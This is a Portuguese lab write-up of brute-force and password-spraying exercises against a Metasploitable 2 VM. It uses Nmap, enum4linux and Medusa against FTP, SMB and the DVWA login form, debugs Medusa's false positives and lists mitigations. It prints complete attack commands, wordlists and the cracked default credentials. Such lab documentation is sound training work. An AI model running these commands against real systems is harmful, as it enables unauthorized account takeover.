# Laboratório Prático: Simulação de Ataques de Força Bruta e Password Spraying com Kali Linux e Medusa

> **⚠️ Aviso Ético / Disclaimer:**  
> Este projeto tem finalidade **estritamente educacional**. Todos os testes foram realizados em um ambiente local, controlado e isolado via rede **Host-Only** no VirtualBox, sem exposição à internet ou uso em sistemas de terceiros. Nunca execute auditorias ou testes de intrusão sem autorização prévia e formal.

## Objetivo
Implementar, documentar e analisar cenários práticos de ataques de credenciais (**Força Bruta** em FTP e formulário Web/DVWA, e **Password Spraying** com enumeração de usuários em SMB) utilizando **Kali Linux** e **Medusa** contra o ambiente vulnerável **Metasploitable 2**, propondo medidas de **prevenção e detecção**.

Este projeto também documenta de forma transparente os **erros, falsos positivos e diagnósticos técnicos** enfrentados durante a automação do ataque ao formulário web do DVWA.

## Arquitetura do Laboratório

- **Hypervisor:** Oracle VirtualBox
- **Rede:** Adaptador Host-Only (sem acesso externo)
- **Máquina Atacante:** Kali Linux
- **Máquina Alvo:** Metasploitable 2 (`192.168.56.101`)

## Ferramentas Utilizadas
- **Kali Linux**
- **Nmap 7.99** (reconhecimento de portas e versões de serviços)
- **Medusa v2.3** (auditoria e automação de tentativas de autenticação)
- **ftp** (validação de acesso FTP)
- **enum4linux v0.9.1** (enumeração SMB/NetBIOS)
- **smbclient** (validação de compartilhamentos SMB)
- **curl** e **Firefox DevTools** (inspeção de requisições e cabeçalhos HTTP)

## Conectividade e Reconhecimento

### Teste de conectividade
```bash
ping -c 3 192.168.56.101
```
O alvo respondeu com **0% de perda de pacotes** (latência média de `0.414 ms`), confirmando a comunicação na rede Host-Only.
### Mapeamento de serviços com Nmap
```bash
nmap -sV -Pn -p 21,22,80,445,139 192.168.56.101
```

Serviços identificados no alvo `192.168.56.101`:
---

##Cenário 1 — Força Bruta em FTP (Porta 21)

### 1.1 Verificação inicial do serviço
```bash
ftp 192.168.56.101
```
Confirmou-se o banner `220 (vsFTPd 2.3.4)`.

### 1.2 Criação das wordlists
Para prova de conceito em ambiente controlado, foram criadas listas enxutas em `/wordlists`:
```bash
echo -e "user\nmsfadmin\nadmin\nroot\nsuperuser" > usersftp.txt
echo -e "123456\npass\nqwarty\nmsfadmin\npasssuperus" > passftp.txt
```

### 1.3 Execução do ataque com Medusa
```bash
sudo medusa -h 192.168.56.101 -U usersftp.txt -P passftp.txt -M ftp -T 6
```
> **Nota técnica:** `-T` define o número de hosts testados em paralelo; para controlar threads simultâneas de login por host, utiliza-se `-t` (minúsculo).

**Resultado obtido:**
```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

### 1.4 Validação do acesso
```bash
ftp 192.168.56.101
```
Login realizado com `msfadmin` / `msfadmin`, retornando **`230 Login successful.`** (`Remote system type is UNIX.`).


---

## Cenário 2 — Enumeração e Password Spraying em SMB (Portas 139/445)

> **Diferença conceitual:**
> - **Brute Force:** testa **várias senhas** em um único usuário.
> - **Password Spraying:** testa **uma ou poucas senhas comuns** em **vários usuários**, reduzindo o risco de bloqueio de contas (*account lockout*).

### 2.1 Enumeração de usuários com `enum4linux`
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
O `enum4linux` identificou o workgroup `WORKGROUP` e permitiu enumerar contas locais do servidor Samba (`user`, `root`, `postgres`, `msfadmin`, `service`, `www-data`, `mysql`, `sshd`, entre outras).

### 2.2 Criação das wordlists para SMB
Com base nos usuários enumerados, foram criadas duas listas curtas (uma com usuários e outra com 4 senhas comuns para o teste de *spraying*):
```bash
echo -e "user\nmsfadmin\nadmin\nservice" > user_smb.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > pass_spray_smb.txt
```
### 2.3 Execução com Medusa (`smbnt`)
```bash
medusa -h 192.168.56.101 -U user_smb.txt -P pass_spray_smb.txt -M smbnt -t 2 -T 50
```
*(Em um password spraying estrito de única senha contra múltiplos usuários, também é possível usar `-p <SENHA_COMUM>`.)*

**Resultado obtido:**
```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

### 2.4 Validação com `smbclient`
```bash
smbclient -L 192.168.56.101 -U msfadmin
```
Após uma primeira tentativa incorreta (`NT_STATUS_LOGON_FAILURE`), a autenticação com a credencial válida listou os compartilhamentos (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`) e revelou a versão **`Samba 3.0.20-Debian`** — além de exigir reconexão via **SMB1**, um importante ponto de atenção de segurança.

---

## Cenário 3 — Formulário Web / DVWA (Porta 80) e Registro de Troubleshooting

Esta seção documenta todo o processo de investigação realizado no formulário de login do DVWA (`http://192.168.56.101/dvwa/login.php`), incluindo os erros encontrados, os falsos positivos e o diagnóstico técnico final.

![Página inicial DVWA](./images/12-web-dvwa-home.png)

### 3.1 Inspeção da requisição no Firefox DevTools
Ao enviar credenciais inválidas (`regis` / `123456`), o DevTools mostrou:
- **Método:** `POST` em `/dvwa/login.php`
- **Status HTTP:** `302` (redirecionamento)
- **Form data:** `username`, `password`, `Login=Login`
- **Mensagem após redirecionamento:** `Login failed`


### 3.2 Wordlists utilizadas
```bash
echo -e "user\nmsfadmin\nadmin\nroot\nsuperuser" > usersweb.txt
echo -e "123456\npassword\nqwarty\nmsfadmin\npasssuperus" > passweb.txt
```

### 3.3 Tentativa 1 — Módulo incorreto (`-M http`) e falsos positivos
```bash
medusa -h 192.168.56.101 -U usersweb.txt -P passweb.txt -M http \
  -m PAGE: '/dvwa/login.php' \
  -m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```
- **Erro observado:** `WARNING: Invalid method: PAGE`, `FORM` e `FAIL=Login failed`.
- **Consequência:** o Medusa marcou **todas as combinações** como `[SUCCESS]` (falso positivo), pois o módulo `http` é destinado à autenticação HTTP via cabeçalho (Basic/Digest/NTLM) — e não a formulários HTML —, além de `^USER^`/`^PASS^` ser sintaxe de outra ferramenta (Hydra).


### 3.4 Tentativa 2 — Módulo `web-form` com erro de *case-sensitivity*
```bash
medusa -h 192.168.56.101 -U usersweb.txt -P passweb.txt -M web-form \
  -m FORM:"dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&login=login" \
  -m DENY-SIGNAL:"login failed" \
  -t 6
```
- **Resultado:** os avisos de método inválido desapareceram, mas **todas as tentativas continuaram retornando `[SUCCESS]`**.
- **Causa:** tanto o PHP (`$_POST['Login']`) quanto o `DENY-SIGNAL` do Medusa diferenciam maiúsculas de minúsculas (*case-sensitive*). No formulário real, os valores eram `Login=Login` e `Login failed` (com `L` maiúsculo).


### 3.5 Diagnóstico técnico com `curl -i` e limitação do HTTP `302`
Para verificar a resposta exata do servidor em um login inválido, foi executado:
```bash
curl -i -X POST http://192.168.56.101/dvwa/login.php \
  -d "username=teste&password=teste&Login=Login"
```
**Principais achados nos cabeçalhos HTTP:**
- `Location: login.php`
- `Content-Length: 0` (corpo vazio — a mensagem `"Login failed"` só aparece após seguir o redirecionamento `302`)
- `Set-Cookie: security=high` (nível de segurança padrão retornado na sessão)

Ao ajustar o comando com `DENY-SIGNAL:"Location: login.php"`, o Medusa v2.3 retornou:
```text
ERROR: The answer was NOT successfully received, understood, and accepted while trying user ...: error code 302
```

### 3.6 Conclusão técnica do cenário Web
A análise comprovou uma **limitação prática do módulo `web-form` do Medusa v2.3** ao lidar com fluxos *Post-Redirect-Get* (HTTP `302` com corpo vazio) e cookies de sessão dinâmicos em `/dvwa/login.php`.

**Alternativas recomendadas para evoluir o teste:**
1. Executar o Medusa no módulo específico de exercícios do DVWA (`/dvwa/vulnerabilities/brute/`), com `DVWA Security` configurado em **`Low`** e envio do cookie `PHPSESSID` (resposta HTTP `200` direta no corpo).
2. Utilizar ferramentas/scripts que gerenciam redirecionamentos `302` e sessões nativamente (como **Hydra**, **Burp Suite** ou um script em **Python** com `requests.Session()`).

---

## 8. Resumo dos Resultados

| Cenário | Porta / Serviço | Ferramenta / Módulo | Resultado | Principal Risco |
| --- | --- | --- | --- | --- |
| **FTP** | `21/tcp` (`vsftpd 2.3.4`) | Medusa (`ftp`) + `ftp` | Sucesso (`msfadmin:msfadmin`) | Credencial fraca/padrão, tráfego em texto claro |
| **SMB** | `139/445/tcp` (`Samba 3.0.20`) | `enum4linux` + Medusa (`smbnt`) + `smbclient` | Sucesso (`msfadmin:msfadmin`, `ADMIN$`) | Enumeração anônima, senha fraca, uso de SMBv1 |
| **Web (DVWA)** | `80/tcp` (`Apache 2.2.8`) | DevTools + Medusa (`http`/`web-form`) + `curl` | Limitação `HTTP 302` diagnosticada | Sessão em `security=high`, fluxo PRG exige ferramenta que siga redirect/cookies |

---

## Medidas de Mitigação e Prevenção

### Medidas gerais
- Adotar **política de senhas fortes e únicas** (evitando credenciais iguais ao nome de usuário, como `msfadmin:msfadmin`).
- Implementar **autenticação multifator (MFA)** sempre que aplicável.
- Configurar **bloqueio temporário de contas** (*account lockout*) e ***rate limiting*** para conter ataques de força bruta.
- Monitorar tentativas repetidas de autenticação com ferramentas de detecção/bloqueio automático (como **Fail2Ban**) e **SIEM**.

---

## Principais Aprendizados
- **Reconhecimento é essencial:** mapear versões reais (`vsftpd 2.3.4`, `Samba 3.0.20`, `Apache 2.2.8`) e o comportamento HTTP (`302`, cookies) evitou conclusões erradas.
- **Nunca confie cegamente em `[SUCCESS]`:** analisar falsos positivos do Medusa evitou documentar resultados inválidos.
- **Depuração técnica importa:** usar `curl -i` e o DevTools permitiu entender exatamente por que uma ferramenta falha em um determinado fluxo de autenticação.
- **Visão de defesa:** cada técnica testada destacou controles práticos que reduzem significativamente a superfície de ataque.

##  Referências
- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
